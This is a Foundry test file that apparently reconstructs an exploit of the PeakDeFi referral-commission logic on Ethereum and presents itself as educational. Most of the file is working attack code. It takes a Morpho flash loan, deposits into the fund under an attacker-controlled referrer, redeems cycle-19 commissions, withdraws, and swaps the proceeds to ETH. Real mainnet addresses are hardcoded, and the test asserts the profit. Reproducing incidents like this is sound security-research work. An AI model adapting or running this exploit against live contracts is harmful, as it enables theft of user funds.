// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// Educational reconstruction of the public PeakDeFi incident, Ethereum, 2026-12-02.
// Published transaction:
// 0xf73b9bd1eadcbbe58695b1bf2ec84a27c360ef3bb94d58e30e6570e21f07aef7
// Fork is one block earlier (26556846). The timestamp is moved to the published
// block so nextPhase() passes its time check while the block number stays put.

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPeakFund {
    function nextPhase() external;
    function depositUSDC(uint256 amount, address referrer) external;
    function withdrawUSDC(uint256 amount) external;
    function peakReferralRedeemCommissionForCycle(uint256 cycle) external;
    function cycleNumber() external view returns (uint256);
    function cyclePhase() external view returns (uint8);
    function peakReferralTotalCommissionOfCycle(uint256 cycle) external view returns (uint256);
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256);
}

interface IWETH is IERC20 {
    function withdraw(uint256) external;
}

contract Referrer {
    address internal immutable attacker;

    constructor() {
        attacker = msg.sender;
    }

    function redeem(IPeakFund fund, IERC20 usdc, uint256 cycle) external {
        fund.peakReferralRedeemCommissionForCycle(cycle);
        usdc.transfer(attacker, usdc.balanceOf(address(this)));
    }
}

contract Exploiter {
    IMorpho internal constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IWETH internal constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    ISwapRouter internal constant ROUTER = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    IPeakFund internal constant FUND = IPeakFund(0x07cDB44fA1E7eCEb638c12A3451A3Dc9CE1400e4);

    uint256 internal constant CYCLE = 19;
    uint256 internal constant LOAN = 50_000_000e6;
    uint256 internal constant SWAP_IN = 1_690_994_702;

    Referrer public referrer;

    function attack() external {
        referrer = new Referrer();
        FUND.nextPhase();
        MORPHO.flashLoan(address(USDC), LOAN, "");
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MORPHO), "only morpho");
        USDC.approve(address(FUND), assets);
        FUND.depositUSDC(assets, address(referrer));
        referrer.redeem(FUND, USDC, CYCLE);
        FUND.withdrawUSDC(assets);
        USDC.approve(address(ROUTER), SWAP_IN);
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(USDC),
                tokenOut: address(WETH),
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: SWAP_IN,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        WETH.withdraw(WETH.balanceOf(address(this)));
        USDC.approve(address(MORPHO), assets);
    }

    receive() external payable {}
}

contract PeakDeFi_exp is Test {
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IPeakFund internal constant FUND = IPeakFund(0x07cDB44fA1E7eCEb638c12A3451A3Dc9CE1400e4);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 26_556_846);
        vm.warp(1_796_388_011);
    }

    function testExploit() public {
        Exploiter exp = new Exploiter();
        console.log("cycle", FUND.cycleNumber());
        console.log("phase", FUND.cyclePhase());
        exp.attack();
        uint256 usdcGain = USDC.balanceOf(address(exp));
        uint256 ethGain = address(exp).balance;
        console.log("USDC profit", usdcGain);
        console.log("ETH profit", ethGain);
        assertGt(usdcGain, 15_000e6, "USDC profit too low");
        assertLt(usdcGain, 15_500e6, "USDC profit too high");
        assertGt(ethGain, 1 ether, "ETH profit too low");
        assertLt(ethGain, 1.1 ether, "ETH profit too high");
    }

    function testNegativeControl_NoDepositNoCommission() public {
        vm.prank(address(0xdead));
        FUND.nextPhase();
        Referrer lone = new Referrer();
        uint256 before = USDC.balanceOf(address(this));
        lone.redeem(FUND, USDC, 19);
        assertEq(USDC.balanceOf(address(this)) - before, 0, "unexpected commission without deposit");
    }
}
